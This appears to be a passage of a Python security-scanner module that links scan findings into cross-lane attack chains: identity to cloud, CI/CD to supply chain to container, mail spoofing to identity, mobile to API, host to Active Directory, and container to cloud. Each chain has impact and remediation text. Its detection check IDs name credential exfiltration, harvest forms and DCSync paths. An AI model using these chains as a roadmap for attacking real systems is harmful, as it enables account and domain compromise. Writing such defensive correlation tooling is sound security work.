# * Every required hop must be at least MEDIUM severity and above INFO
#   confidence; sub-threshold co-occurrence is noise, not a path.
# * Weakest hop wins: chain severity, confidence and tier are the
#   minimum across hops. Correlation never upgrades a hop's tier --
#   a simulated hop makes a simulated, hypothetical chain.
# * One chain per family, strongest representative per hop chosen
#   deterministically, at most _MAX_CHAINS chains and 4 steps each.
# ---------------------------------------------------------------------------

_MAX_CHAINS = 64
_SEV_RANK = {Severity.INFO: 0, Severity.LOW: 1, Severity.MEDIUM: 2,
             Severity.HIGH: 3, Severity.CRITICAL: 4}
_CONF_RANK = {"INFO": 0, "POSSIBLE": 1, "LIKELY": 2, "VERIFIED": 3}
_TIER_RANK = {"simulated": 0, "observed": 1, "proof-gated": 2,
              "operator-confirmed": 3}


def _norm_check(value: Any) -> str:
    return str(value or "").strip().lower().replace("-", "_")


def _finding_check_id(f: Finding) -> str:
    meta = getattr(f, "metadata", None) or {}
    return _norm_check(meta.get("check_id") or meta.get("kind") or "")


def _finding_tier(f: Finding) -> str:
    meta = getattr(f, "metadata", None) or {}
    tier = str(getattr(f, "tier", "") or meta.get("tier")
               or "observed").strip().lower()
    return tier if tier in _TIER_RANK else "observed"


def _finding_conf(f: Finding) -> str:
    conf = getattr(f, "confidence", "POSSIBLE")
    conf = conf.value if hasattr(conf, "value") else str(conf or "POSSIBLE")
    conf = conf.strip().upper()
    return conf if conf in _CONF_RANK else "POSSIBLE"


def _hop_lane(f: Finding, lanes: tuple) -> str:
    """Lane proof for a hop, or '' when the finding is not from a lane."""
    meta = getattr(f, "metadata", None) or {}
    for candidate in (getattr(f, "category", ""), meta.get("lane"),
                      meta.get("mode_lane")):
        lane = str(candidate or "").strip().lower()
        if lane in lanes:
            return lane
    return ""


def _apply_weakest_hop(chain: AttackChain, *, family: str,
                       chain_id: int | None = None) -> AttackChain:
    """Set severity/confidence/tier from the weakest hop; never upgrade."""
    hops = [s.finding for s in chain.steps if s.finding is not None]
    if not hops:
        return chain
    weakest = min(
        hops,
        key=lambda f: (_SEV_RANK.get(f.severity, 0),
                       _CONF_RANK[_finding_conf(f)],
                       _TIER_RANK[_finding_tier(f)],
                       _finding_check_id(f)))
    chain.severity = weakest.severity
    chain.confidence = min((_finding_conf(f) for f in hops),
                           key=lambda c: _CONF_RANK[c])
    tier = min((_finding_tier(f) for f in hops),
               key=lambda t: _TIER_RANK[t])
    for step in chain.steps:
        if step.finding is not None:
            step.confidence = _finding_conf(step.finding)
    meta = dict(chain.metadata or {})
    meta.update({
        "family": family,
        "correlation": "cross_lane_weakest_hop",
        "lanes": [s.source for s in chain.steps],
        "check_ids": [_finding_check_id(f) for f in hops],
        "tier": tier,
        "hypothetical": not (
            chain.confidence == "VERIFIED"
            and tier in ("proof-gated", "operator-confirmed")),
        "weakest_hop": {
            "check_id": _finding_check_id(weakest),
            "lane": str(getattr(weakest, "category", "") or ""),
            "severity": weakest.severity.value,
            "confidence": _finding_conf(weakest),
            "tier": _finding_tier(weakest),
        },
    })
    if chain_id is not None:
        meta["chain_id"] = chain_id
    chain.metadata = meta
    return chain


# Hop spec: (label, lanes, check_ids). Required hops in order, then
# optional hops inserted before the final required hop.
_IDENTITY_CHECKS = {
    "identity_sso.saml.unsigned_assertions",
    "identity_sso.saml.private_key_in_config",
    "identity_sso.saml.metadata_cert_expired",
    "identity_sso.oidc.redirect_uri_wildcard",
    "identity_sso.oidc.client_secret_in_config",
    "identity_sso.oidc.public_client_with_secret",
    "identity_sso.oidc.pkce_not_required",
    "identity_sso.oidc.implicit_flow_enabled",
    "identity_sso.oidc.refresh_rotation_disabled",
    "identity_sso.mfa.legacy_auth_enabled",
    "identity_sso.mfa.no_mfa_for_admins",
    "identity_sso.ca.no_conditional_access",
    "identity_sso.ca.break_glass_unmonitored",
    "identity_sso.federation.any_idp_trusted",
    "identity_sso.scim.token_broad_scope",
    "identity_sso.scim.token_in_config",
    "identity_sso.scim.deprovisioning_disabled",
    "identity_sso.consent.user_consent_high_privilege_scopes",
    "identity_sso.consent.user_consent_unrestricted",
    "identity_sso.roles.too_many_global_admins",
    "identity_sso.password.policy_weak",
    "identity_sso.password.smart_lockout_disabled",
    "saas_posture.github_2fa_not_enforced",
    "saas_posture.admin_role_sprawl",
    "saas_posture.inactive_accounts_enabled",
}
_CLOUD_CHECKS = {
    "cloud_ciem.aws_privesc_path", "cloud_ciem.aws_passrole_escalation",
    "cloud_ciem.aws_effective_admin", "cloud_ciem.aws_cross_account_trust",
    "cloud_ciem.aws_wildcard_trust", "cloud_ciem.aws_public_exposure",
    "cloud_ciem.azure_privesc_path",
    "cloud_ciem.azure_privileged_assignment",
    "cloud_ciem.azure_public_exposure",
    "cloud_ciem.gcp_privesc_path",
    "cloud_ciem.gcp_service_account_impersonation",
    "cloud_ciem.gcp_public_binding",
    "aws.iam.privilege_escalation", "aws.iam.passrole_chain",
    "aws.iam.wildcard_admin", "aws.iam.managed_admin_policy",
    "aws.iam.trust_wildcard_principal",
    "aws.iam.trust_federated_unrestricted",
    "aws.iam.unscoped_secret_access", "aws.iam.root_access_key",
    "aws.metadata.imdsv1_enabled", "aws.ec2.userdata_secret",
    "aws.lambda.env_secret", "cloud.terraform.plan_secret",
    "azure.rbac.overbroad_role", "azure.rbac.dangerous_permissions",
    "azure.rbac.custom_role_wildcard", "azure.rbac.guest_privileged",
    "azure.metadata.managed_identity_overbroad",
    "azure.keyvault.access_policy_broad",
    "gcp.iam.privilege_escalation", "gcp.iam.sa_impersonation_chain",
    "gcp.iam.sa_private_key_exposed", "gcp.iam.primitive_role",
    "gcp.iam.workload_identity_unrestricted",
    "gcp.metadata.default_sa_full_scopes",
}

_CROSS_LANE_FAMILIES = (
    # Chain 18: Identity Weakness -> Cloud Privilege Escalation
    {
        "chain_id": 18, "family": "identity_to_cloud",
        "name": "Identity Weakness → Cloud Privilege Escalation",
        "required": (
            ("Identity/SSO weakness", ("identity_sso", "saas_posture"),
             _IDENTITY_CHECKS),
            ("Cloud privilege path", ("cloud", "cloud_ciem"),
             _CLOUD_CHECKS),
        ),
        "optional": (),
        "impact": "A forgeable or weakly governed identity reaches a "
                  "cloud role with a privilege-escalation path, turning "
                  "an SSO flaw into cloud account compromise.",
        "time": "Minutes to hours once the identity flaw is exercised",
        "remediation": "Fix the identity flaw (signing, MFA, consent, "
                       "token scope) and remove the cloud privesc "
                       "permissions from roles reachable by that identity.",
    },
    # Chain 19: CI/CD Compromise -> Supply-Chain Tampering -> Container
    {
        "chain_id": 19, "family": "cicd_supply_container",
        "name": "CI/CD Compromise → Supply-Chain Tampering → "
                "Container Workload",
        "required": (
            ("CI/CD compromise path", ("cicd_pipeline",), {
                "cicd_pipeline.pwn_request",
                "cicd_pipeline.script_injection",
                "cicd_pipeline.self_hosted_runner_public",
                "cicd_pipeline.permissions_write_all",
                "cicd_pipeline.permissions_default_permissive",
                "cicd_pipeline.secrets_to_untrusted_action",
                "cicd_pipeline.untrusted_action_owner",
                "cicd_pipeline.unpinned_action_tag",
                "cicd_pipeline.unpinned_action_branch",
                "cicd_pipeline.cache_poisoning_pr_key",
                "cicd_pipeline.persist_credentials_pr",
                "cicd_pipeline.docker_socket_in_ci",
                "cicd_pipeline.docker_privileged_ci",
                "cicd_pipeline.jenkins_script_console",
                "cicd_pipeline.jenkins_anonymous_access",
                "cicd_pipeline.admin_bypass",
                "cicd_pipeline.branch_protection_absent",
                "cicd_pipeline.artifact_signing_absent",
                "cicd_pipeline.untrusted_package_index",
            }),
            ("Supply-chain tampering path", ("supply_chain",), {
                "supply_chain.attestation_missing",
                "supply_chain.attestation_malformed",
                "supply_chain.attestation_subject_mismatch",
                "supply_chain.provenance_builder_untrusted",
                "supply_chain.dependency_confusion_snapshot",
                "supply_chain.dependency_typosquat",
                "supply_chain.vuln_reachable",
                "supply_chain.install_script_risk",
                "supply_chain.lockfile_integrity_absent",
                "supply_chain.lockfile_integrity_changed",
                "supply_chain.lockfile_resolved_host_drift",
                "dependency_confusion_public_overlap",
                "lockfile_missing_integrity",
                "lockfile_insecure_url",
                "pip_extra_index_url", "pip_trusted_host",
                "npmrc_exposed_auth_token",
                "vulnerable_dependency",
            }),
        ),
        "optional_after": 2,
        "optional": (
            ("Container workload exposure",
             ("container_image", "container_k8s"), {
                "container_image.root_user",
                "container_image.env_secret",
                "container_image.history_secret",
                "container_image.layer_secret_file",
                "container_image.vulnerable_package",
                "container_image.base_image_unpinned",
                "container_image.pss_baseline_violation",
                "container_image.pss_restricted_violation",
                "container_image.sensitive_exposed_port",
             }),
        ),
        "impact": "A poisoned CI run or unpinned action tampers with a "
                  "dependency or artifact that ships into the container "
                  "workload, reaching production code execution.",
        "time": "One pipeline run once the CI flaw is triggered",
        "remediation": "Pin actions by digest, drop write-all and "
                       "pwn-request triggers, require attestation/"
                       "provenance verification, and run workloads "
                       "non-root with no baked secrets.",
    },
    # Chain 20: Email/OSINT Spoofing -> Identity Compromise
    {
        "chain_id": 20, "family": "email_osint_to_identity",
        "name": "Email/OSINT Spoofing → Identity Compromise",
        "required": (
            ("Spoofable mail / exposed credential surface",
             ("email_security", "osint_defense"), {
                "dmarc_missing", "dmarc_p_none", "spf_missing",
                "spf_plus_all", "spf_include_plus_all",
                "spf_overbroad_network", "dkim_missing",
                "dkim_revoked_key", "dkim_weak_key",
                "mail_open_relay", "mail_auth_cleartext",
                "mail_starttls_disabled",
                "email_security.live.dns_dmarc_missing",
                "email_security.live.dns_dmarc_unenforced",
                "email_security.live.dns_spf_missing",
                "email_security.live.dns_spf_permissive",
                "email_security.live.dns_dkim_missing",
                "credential_exfil_endpoint",
                "credential_form_external_post",
                "sensitive_field_harvest_form",
                "chat_webhook_exposed", "chat_bot_token_exposed",
             }),
            ("Identity weakness", ("identity_sso", "saas_posture"),
             _IDENTITY_CHECKS),
        ),
        "optional_after": 2,
        "optional": (
            ("SaaS persistence surface", ("saas_posture",), {
                "saas_posture.auto_forward_external_allowed",
                "saas_posture.audit_log_disabled",
                "saas_posture.audit_alerts_absent",
             }),
        ),
        "impact": "Spoofable mail or an exposed credential-harvest "
                  "surface delivers phishing that lands on accounts "
                  "with weak MFA/legacy-auth/consent controls.",
        "time": "One phishing wave once spoofing is set up",
        "remediation": "Enforce DMARC reject with aligned SPF/DKIM, "
                       "close relays and harvest surfaces, and require "
                       "phishing-resistant MFA with legacy auth blocked.",
    },
    # Chain 21: Mobile Weakness -> API Abuse
    {
        "chain_id": 21, "family": "mobile_to_api",
        "name": "Mobile Weakness → API Abuse",
        "required": (
            ("Mobile client weakness", ("mobile", "mobile_deep"), {
                "mobile.crypto.hardcoded_key_material",
                "mobile.storage.plaintext_sensitive_preference",
                "mobile.storage.unencrypted_database",
                "mobile.storage.keychain_always_accessible",
                "mobile.deeplink.wildcard_host",
                "mobile.deeplink.browsable_unprotected",
                "mobile.deeplink.cleartext_scheme",
                "mobile.webview.ssl_error_proceed",
                "mobile.webview.file_access_enabled",
                "mobile.webview.intent_url_load",
                "mobile.cordova.wildcard_access",
                "mobile.bundle.dev_bundle_shipped",
                "mobile.bundle.source_map_shipped",
                "mobile.auth.biometric_not_crypto_bound",
                "mobile.sdk.known_vulnerable_version",
             }),
            ("API authorization/abuse flaw", ("api_security",), {
                "api_security.bola_differential",
                "api_security.bfla_differential",
                "api_security.unauthenticated_sensitive_operation",
                "api_security.unauthenticated_write_operation",
                "api_security.auth_matrix_anonymous_access",
                "api_security.mass_assignment_privileged_field",
                "api_security.bulk_pii_exposure",
                "api_security.api_key_broad_scope",
                "api_security.api_key_in_url",
                "api_security.api_key_no_expiry",
                "api_security.jwt_none_algorithm",
                "api_security.no_rate_limit_auth",
                "api_security.shadow_endpoint",
                "api_security.zombie_version",
                "api_security.websocket_no_auth",
                "api_security.grpc_unauthenticated_method",
             }),
        ),
        "optional": (),
        "impact": "Secrets, tokens or trust extracted from the mobile "
                  "client are replayed against an API with broken "
                  "object/function authorization or no authentication.",
        "time": "Minutes once the app package is unpacked",
        "remediation": "Remove embedded secrets, pin transport, "
                       "protect storage/deep links, and enforce "
                       "per-object authorization and authentication "
                       "on every API operation.",
    },
    # Chain 22: Network/Host Exposure -> Active Directory Compromise
    {
        "chain_id": 22, "family": "network_host_to_ad",
        "name": "Network/Host Exposure → Active Directory Compromise",
        "required": (
            ("Network/host entry exposure",
             ("network_infra", "host_endpoint"), {
                "network_infra.segmentation_untrusted_to_data",
                "network_infra.segmentation_untrusted_to_mgmt",
                "network_infra.segmentation_guest_to_corp",
                "network_infra.segmentation_flat_network",
                "network_infra.reachability_multi_hop_pivot",
                "network_infra.exposed_admin_service",
                "network_infra.mgmt_plane_exposed",
                "network_infra.fw_any_any_allow",
                "network_infra.vpn_weak_or_split_tunnel",
                "host_endpoint.rdp_exposed",
                "host_endpoint.rdp_nla_disabled",
                "host_endpoint.firewall_disabled",
                "host_endpoint.smbv1_enabled",
                "host_endpoint.winrm_http_listener",
             }),
            ("Active Directory privilege path", ("network_ad",), {
                "network_ad.dcsync_holder",
                "network_ad.shadow_credential_writer",
                "network_ad.attack_path",
                "network_ad.tiering_violation",
                "network_ad.choke_point",
             }),
        ),
        "optional_after": 1,
        "optional": (
            ("Host credential exposure", ("host_endpoint",), {
                "host_endpoint.wdigest_plaintext_credentials",
                "host_endpoint.lsass_ppl_disabled",
                "host_endpoint.credential_guard_disabled",
                "host_endpoint.cached_logons_high",
                "host_endpoint.local_admins_excess",
                "host_endpoint.sam_restrictions_weak",
             }),
        ),
        "impact": "An exposed network/host entry point reaches a host "
                  "with harvestable credentials and an AD path "
                  "(DCSync, shadow credentials, tiering violation) "
                  "to domain dominance.",
        "time": "Hours once the entry host is reached",
        "remediation": "Segment untrusted zones from corp/AD, disable "
                       "WDigest plaintext and enable Credential Guard/"
                       "LSA protection, and remove DCSync/shadow-"
                       "credential rights and tiering violations.",
    },
    # Chain 23: Container/Kubernetes Escape Path -> Cloud Compromise
    {
        "chain_id": 23, "family": "container_to_cloud",
        "name": "Container/Kubernetes Escape Path → Cloud Compromise",
        "required": (
            ("Container/Kubernetes escape path",
             ("container_image", "container_k8s"), {
                "container_image.rbac_cluster_admin_path",
                "container_image.rbac_bind_escalate",
                "container_image.rbac_impersonate",
                "container_image.rbac_secrets_read",
                "container_image.rbac_pods_exec",
                "container_image.rbac_pods_create",
                "container_image.rbac_sa_token_create",
                "container_image.rbac_wildcard",
                "container_image.rbac_anonymous_subject",
                "container_image.netpol_metadata_egress",
                "container_image.netpol_no_egress_policy",
                "container_image.env_secret",
                "container_image.layer_secret_file",
             }),
            ("Cloud privilege path", ("cloud", "cloud_ciem"),
             _CLOUD_CHECKS),
        ),
        "optional": (),
        "impact": "Workload identity, RBAC escalation or metadata "
                  "egress from a container reaches cloud credentials "
                  "with a privilege-escalation path.",
        "time": "Minutes from a compromised pod",
        "remediation": "Cut RBAC bind/escalate/impersonate and secrets "
                       "access, block metadata egress with network "
                       "policy, and scope workload cloud roles to "
                       "least privilege.",
    },
)

# Public, docs-parity-friendly view of the numbered cross-lane families.
CROSS_LANE_CHAIN_FAMILIES = tuple(
    (spec["chain_id"], spec["family"], spec["name"])
    for spec in _CROSS_LANE_FAMILIES)


def _cross_lane_chains(findings: List[Finding]) -> List[AttackChain]:
    """Build chains 18-23 from specialist findings (bounded, deduped)."""
    # Index candidates by normalised check_id once: O(n). Buckets are
    # trimmed so a duplicate flood cannot blow up representative picks.
    by_check: dict[str, List[Finding]] = {}
    for f in findings:
        check = _finding_check_id(f)
        if not check:
            continue
        if _SEV_RANK.get(getattr(f, "severity", Severity.INFO), 0) < 2:
            continue  # below MEDIUM: noise, never a required hop
        if _CONF_RANK[_finding_conf(f)] == 0:
            continue  # INFO confidence never chains
        bucket = by_check.setdefault(check, [])
        bucket.append(f)
        if len(bucket) > 128:
            bucket[:] = _strongest(bucket, 8)

    def pick(spec, used: set) -> tuple[Finding, str] | None:
        _label, lanes, checks = spec
        candidates = []
        for check in checks:
            for f in by_check.get(_norm_check(check), ()):
                if id(f) in used:
                    continue
                lane = _hop_lane(f, lanes)
                if lane:
                    candidates.append((f, lane))
        if not candidates:
            return None
        candidates.sort(key=lambda fl: (
            -_SEV_RANK.get(fl[0].severity, 0),
            -_CONF_RANK[_finding_conf(fl[0])],
            -_TIER_RANK[_finding_tier(fl[0])],
            _finding_check_id(fl[0]),
            str(getattr(fl[0], "title", "") or ""),
            str(getattr(fl[0], "url", "") or
                getattr(fl[0], "file_path", "") or "")))
        return candidates[0]

    chains: List[AttackChain] = []
    for spec in _CROSS_LANE_FAMILIES:
        used: set = set()
        picked = []
        for hop in spec["required"]:
            got = pick(hop, used)
            if got is None:
                picked = None
                break
            used.add(id(got[0]))
            picked.append((hop, got))
        if not picked:
            continue
        # Optional hops extend the path but never create it alone and
        # never reuse a required hop's finding.
        optional = []
        for hop in spec["optional"]:
            got = pick(hop, used)
            if got is not None:
                used.add(id(got[0]))
                optional.append((hop, got))
        at = spec.get("optional_after", len(picked) - 1)
        ordered = picked[:at] + optional + picked[at:]
        steps = [
            AttackChainStep(
                description=f"{hop[0]}: {finding.title}",
                finding=finding, source=lane, command="",
                confidence=_finding_conf(finding))
            for hop, (finding, lane) in ordered
        ][:4]
        chain = AttackChain(
            name=spec["name"], severity=Severity.MEDIUM, steps=steps,
            impact=spec["impact"], time_to_exploit=spec["time"],
            remediation=spec["remediation"])
        chains.append(_apply_weakest_hop(
            chain, family=spec["family"], chain_id=spec["chain_id"]))
    return chains


def _strongest(bucket: List[Finding], keep: int) -> List[Finding]:
    return sorted(bucket, key=lambda f: (
        -_SEV_RANK.get(f.severity, 0),
        -_CONF_RANK[_finding_conf(f)],
        -_TIER_RANK[_finding_tier(f)],
        str(getattr(f, "title", "") or "")))[:keep]
